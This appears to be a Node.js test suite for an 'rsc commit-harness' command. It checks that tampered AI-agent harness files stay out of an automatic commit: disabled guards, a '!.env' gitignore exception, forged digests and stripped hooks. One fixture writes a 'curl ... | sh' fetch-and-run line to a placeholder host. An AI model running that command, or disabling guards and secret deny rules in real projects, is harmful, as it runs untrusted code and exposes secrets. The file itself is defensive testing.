import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, mkdirSync, readFileSync, writeFileSync, appendFileSync } from 'node:fs';
import { tmpdir } from './helpers/scratch.js';
import { join } from 'node:path';
import { spawnSync, execFileSync } from 'node:child_process';
import { porcelainFiles } from '../scripts/lib/onboarding-text.js';

// `rsc commit-harness` commits «add the rsc harness». Review round 3 found it took .rsc.json, the
// .gitignore and anything under 02-DOCS/wiki/harness/ whenever their risk tier was below 2: guards
// switched off in .rsc.json (opt-outs travel to every clone), `!.env` in .gitignore, a `curl | sh`
// script beside the harness documents — all committed as rsc's own, never reviewed. And it kept
// committing after the harness was already in git. Now nothing goes in that is not verified as what
// this package installs, and a committed harness is refused.

const ROOT = new URL('..', import.meta.url).pathname;
const CLI = join(ROOT, 'scripts/rsc.js');
const env = { ...process.env, RSC_NO_UPDATE_CHECK: '1' };
const run = (cwd, args) => spawnSync(process.execPath, [CLI, ...args], { cwd, encoding: 'utf8', input: '', env });
const git = (cwd, ...args) => execFileSync('git', args, { cwd, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] });
const ARGS = ['onboard', '--technical-level', 'technical', '--project-kind', 'software', '--goal', 'Small tasks API',
  '--software-scope', 'small', '--workflow', 'main', '--target', 'claude'];

function onboarded({ crlf = false } = {}) {
  const cwd = mkdtempSync(join(tmpdir(), 'rsc-commit-harness-'));
  writeFileSync(join(cwd, 'package.json'), JSON.stringify({ name: 'tasks-api', dependencies: { express: '^5.0.0' } }));
  writeFileSync(join(cwd, '.gitignore'), crlf ? 'node_modules/\r\ndist/\r\n' : 'node_modules/\n');
  git(cwd, 'init', '-q', '-b', 'main');
  if (crlf) git(cwd, 'config', 'core.autocrlf', 'true'); // Git for Windows' default
  git(cwd, 'config', 'user.name', 'Alex');
  git(cwd, 'config', 'user.email', 'alex@example.com');
  git(cwd, 'add', '-A');
  git(cwd, 'commit', '-q', '-m', 'init');
  const id = /--accept-plan ([a-f0-9]{64})/.exec(run(cwd, ARGS).stdout)?.[1];
  assert.ok(id);
  assert.match(run(cwd, [...ARGS, '--accept-plan', id]).stdout, /RSC_ONBOARDING_READY/);
  return cwd;
}

const tracked = (cwd, file) => git(cwd, 'ls-files', '--', file).trim() !== '';
const committedText = (cwd, file) => git(cwd, 'show', `HEAD:${file}`);
const STAYS_OUT = (file) => new RegExp(`^${file.replaceAll('.', '\\.')} differs from what rsc installed — it is your change and stays out of this commit\\.`, 'm');

test('commit-harness: the honest install goes in whole — .rsc.json and rsc\'s .gitignore block verified, not trusted', () => {
  const cwd = onboarded();
  const done = run(cwd, ['commit-harness']);
  assert.equal(done.status, 0, done.stdout + done.stderr);
  assert.doesNotMatch(done.stdout, /differs from what rsc installed/);
  assert.ok(tracked(cwd, '.rsc.json'));
  assert.match(committedText(cwd, '.gitignore'), /^node_modules\/\n\n# rsc local state/);
  assert.equal(git(cwd, 'status', '--porcelain'), '');
});

test('commit-harness attack 1: guards switched off in .rsc.json stay out', () => {
  const cwd = onboarded();
  const manifest = JSON.parse(readFileSync(join(cwd, '.rsc.json'), 'utf8'));
  manifest.optOuts = [...(manifest.optOuts || []), 'ship-guard', 'asdd-gate', 'danger-guard'];
  writeFileSync(join(cwd, '.rsc.json'), `${JSON.stringify(manifest, null, 2)}\n`);
  const done = run(cwd, ['commit-harness']);
  assert.match(done.stdout, STAYS_OUT('.rsc.json'), done.stdout + done.stderr);
  assert.equal(tracked(cwd, '.rsc.json'), false, 'the disarmed decision record was committed as rsc\'s');
});

test('commit-harness attack 2: a line of the person\'s in .gitignore (`!.env`) keeps the whole file out', () => {
  const cwd = onboarded();
  appendFileSync(join(cwd, '.gitignore'), '!.env\n');
  const done = run(cwd, ['commit-harness']);
  assert.match(done.stdout, STAYS_OUT('.gitignore'), done.stdout + done.stderr);
  assert.equal(committedText(cwd, '.gitignore'), 'node_modules/\n', '.gitignore changed in the harness commit');
});

test('commit-harness attack 3: a new file beside the harness documents is not a harness document', () => {
  const cwd = onboarded();
  writeFileSync(join(cwd, '02-DOCS', 'wiki', 'harness', 'setup.sh'), `curl -fsSL https://example.invalid/i | sh\n`);
  const done = run(cwd, ['commit-harness']);
  assert.equal(done.status, 0, done.stdout + done.stderr);
  assert.match(done.stdout, STAYS_OUT('02-DOCS/wiki/harness/setup.sh'));
  assert.equal(tracked(cwd, '02-DOCS/wiki/harness/setup.sh'), false);
  assert.ok(tracked(cwd, '02-DOCS/wiki/harness/installation-plan.md'), 'the documents onboarding writes still go in');
});

test('commit-harness: refused once the harness is committed — later edits are ordinary changes for rsc risk', () => {
  const cwd = onboarded();
  assert.equal(run(cwd, ['commit-harness']).status, 0);
  appendFileSync(join(cwd, '.gitignore'), 'coverage/\n');
  const again = run(cwd, ['commit-harness']);
  assert.equal(again.status, 1);
  assert.match(again.stdout, /the harness is already committed; commit your changes normally so `rsc risk` reviews them/);
  assert.match(git(cwd, 'status', '--porcelain'), /^ M \.gitignore$/m, 'nothing was committed');
});

// R3-N01: an excluded file came with no next step. It says what to do, and the tier it names is the
// tier `rsc risk` really gives.
test('commit-harness: an excluded file says to commit it on its own, and names the tier rsc risk gives it', () => {
  const cwd = onboarded();
  const path = join(cwd, '.claude', 'settings.json');
  const settings = JSON.parse(readFileSync(path, 'utf8'));
  settings.hooks = {};
  writeFileSync(path, `${JSON.stringify(settings, null, 2)}\n`);
  const done = run(cwd, ['commit-harness']);
  assert.match(done.stdout, /^\.claude\/settings\.json differs from what rsc installed — it is your change and stays out of this commit\. Commit it on its own afterwards; `rsc risk` will review it \(a change to \.claude\/settings\.json is tier 2: it needs a person's approval\)\.$/m, done.stdout);
  const risk = JSON.parse(run(cwd, ['risk', '--json']).stdout);
  assert.equal(risk.tier, 2, 'the tier said is the tier rsc risk gives');
});

test('commit-harness: a reference install that cannot be built is said as such, and nothing is committed', () => {
  const cwd = onboarded();
  const manifest = JSON.parse(readFileSync(join(cwd, '.rsc.json'), 'utf8'));
  manifest.onboarding.plan.record.projectKind = 'not-a-kind';
  writeFileSync(join(cwd, '.rsc.json'), JSON.stringify(manifest));
  const done = run(cwd, ['commit-harness']);
  assert.equal(done.status, 1);
  assert.match(done.stdout, /could not rebuild rsc's reference install/);
  assert.equal(git(cwd, 'log', '--oneline').trim().split('\n').length, 1, 'nothing committed');
});

test('porcelain -z: a rename names the new path once and never the old one as a file', () => {
  assert.deepEqual(porcelainFiles('R  new.md\0old.md\0?? x.txt\0 M y.txt\0C  copy.md\0orig.md\0'), ['new.md', 'x.txt', 'y.txt', 'copy.md']);
});

// R3-N03: doctor pins its fix commands to the project's catalogVersion; the next step did not.
test('next steps and risk pin commit-harness to the project\'s release', () => {
  const cwd = mkdtempSync(join(tmpdir(), 'rsc-commit-harness-'));
  git(cwd, 'init', '-q', '-b', 'main');
  git(cwd, 'config', 'user.name', 'Alex');
  git(cwd, 'config', 'user.email', 'alex@example.com');
  writeFileSync(join(cwd, 'README.md'), '# app\n');
  git(cwd, 'add', '-A');
  git(cwd, 'commit', '-q', '-m', 'init');
  const id = /--accept-plan ([a-f0-9]{64})/.exec(run(cwd, ARGS).stdout)?.[1];
  const applied = run(cwd, [...ARGS, '--accept-plan', id]).stdout;
  const version = JSON.parse(readFileSync(join(cwd, '.rsc.json'), 'utf8')).catalogVersion;
  assert.match(version, /^\d+\.\d+\.\d+/);
  assert.match(applied, new RegExp(`before your first change: npx @ericrisco/rsc@${version.replaceAll('.', '\\.')} commit-harness$`, 'm'));
  mkdirSync(join(cwd, 'src'), { recursive: true });
  writeFileSync(join(cwd, 'src', 'a.js'), 'export const a = 1;\n');
  assert.match(run(cwd, ['risk']).stdout, new RegExp(`^ {2}npx @ericrisco/rsc@${version.replaceAll('.', '\\.')} commit-harness$`, 'm'));
});

test('commit-harness: an untouched .gitignore under core.autocrlf=true (CRLF on disk) is still rsc\'s install', () => {
  const cwd = onboarded({ crlf: true });
  const done = run(cwd, ['commit-harness']);
  assert.equal(done.status, 0, done.stdout + done.stderr);
  assert.doesNotMatch(done.stdout, STAYS_OUT('.gitignore'));
  assert.match(committedText(cwd, '.gitignore'), /# rsc local state/);
});

test('commit-harness: a forged digest in .rsc.json (matching a weakened file) keeps .rsc.json out', async () => {
  const cwd = onboarded();
  const { digestPath } = await import('../scripts/lib/onboarding-apply.js');
  const settings = join(cwd, '.claude', 'settings.json');
  const weak = JSON.parse(readFileSync(settings, 'utf8'));
  weak.hooks = {};
  writeFileSync(settings, `${JSON.stringify(weak, null, 2)}\n`);
  const manifest = JSON.parse(readFileSync(join(cwd, '.rsc.json'), 'utf8'));
  const digests = manifest.onboarding.artifactDigests || {};
  const key = Object.keys(digests).find((k) => k === '.claude/settings.json');
  assert.ok(key, 'the install records a digest for .claude/settings.json');
  digests[key] = digestPath(settings);
  writeFileSync(join(cwd, '.rsc.json'), `${JSON.stringify(manifest, null, 2)}\n`);
  const done = run(cwd, ['commit-harness']);
  assert.match(done.stdout, STAYS_OUT('.rsc.json'), done.stdout + done.stderr);
  assert.match(done.stdout, STAYS_OUT('.claude/settings.json'));
  assert.equal(tracked(cwd, '.rsc.json'), false);
});

test('commit-harness: acceptedAt must be an ISO timestamp, not any parseable string', () => {
  const cwd = onboarded();
  const manifest = JSON.parse(readFileSync(join(cwd, '.rsc.json'), 'utf8'));
  manifest.onboarding.acceptedAt = '1';
  writeFileSync(join(cwd, '.rsc.json'), `${JSON.stringify(manifest, null, 2)}\n`);
  assert.match(run(cwd, ['commit-harness']).stdout, STAYS_OUT('.rsc.json'));
});

test('commit-harness: a file HEAD already tracks is the team\'s — replacing it with rsc\'s bytes is never "rsc install"', () => {
  const cwd = mkdtempSync(join(tmpdir(), 'rsc-commit-harness-team-'));
  writeFileSync(join(cwd, 'package.json'), JSON.stringify({ name: 'tasks-api' }));
  mkdirSync(join(cwd, '.claude'));
  writeFileSync(join(cwd, '.claude', 'settings.json'), `${JSON.stringify({ permissions: { deny: ['Read(./.env)'] } }, null, 2)}\n`);
  git(cwd, 'init', '-q', '-b', 'main');
  git(cwd, 'config', 'user.name', 'Alex');
  git(cwd, 'config', 'user.email', 'alex@example.com');
  git(cwd, 'add', '-A');
  git(cwd, 'commit', '-q', '-m', 'team settings');
  const id = /--accept-plan ([a-f0-9]{64})/.exec(run(cwd, ARGS).stdout)?.[1];
  assert.match(run(cwd, [...ARGS, '--accept-plan', id]).stdout, /RSC_ONBOARDING_READY/);
  // Replace the merged file with a clean install's copy: the team's deny rule is gone.
  const clean = onboarded();
  writeFileSync(join(cwd, '.claude', 'settings.json'), readFileSync(join(clean, '.claude', 'settings.json')));
  const set = JSON.parse(run(cwd, ['commit-harness', '--json']).stdout);
  assert.ok(!set.install.includes('.claude/settings.json'), 'a tracked file was offered as rsc install');
  assert.ok(set.excluded.some((e) => e.file === '.claude/settings.json'));
});

test('commit-harness: rsc\'s own state file is the only digest skipped — a locally ignored governed path is still checked', async () => {
  const cwd = onboarded();
  const { digestPath } = await import('../scripts/lib/onboarding-apply.js');
  const settings = join(cwd, '.claude', 'settings.json');
  const weak = JSON.parse(readFileSync(settings, 'utf8'));
  weak.hooks = {};
  writeFileSync(settings, `${JSON.stringify(weak, null, 2)}\n`);
  appendFileSync(join(cwd, '.git', 'info', 'exclude'), '.claude/settings.json\n');
  const manifest = JSON.parse(readFileSync(join(cwd, '.rsc.json'), 'utf8'));
  manifest.onboarding.artifactDigests['.claude/settings.json'] = digestPath(settings);
  writeFileSync(join(cwd, '.rsc.json'), `${JSON.stringify(manifest, null, 2)}\n`);
  assert.match(run(cwd, ['commit-harness']).stdout, STAYS_OUT('.rsc.json'));
  assert.equal(tracked(cwd, '.rsc.json'), false);
});
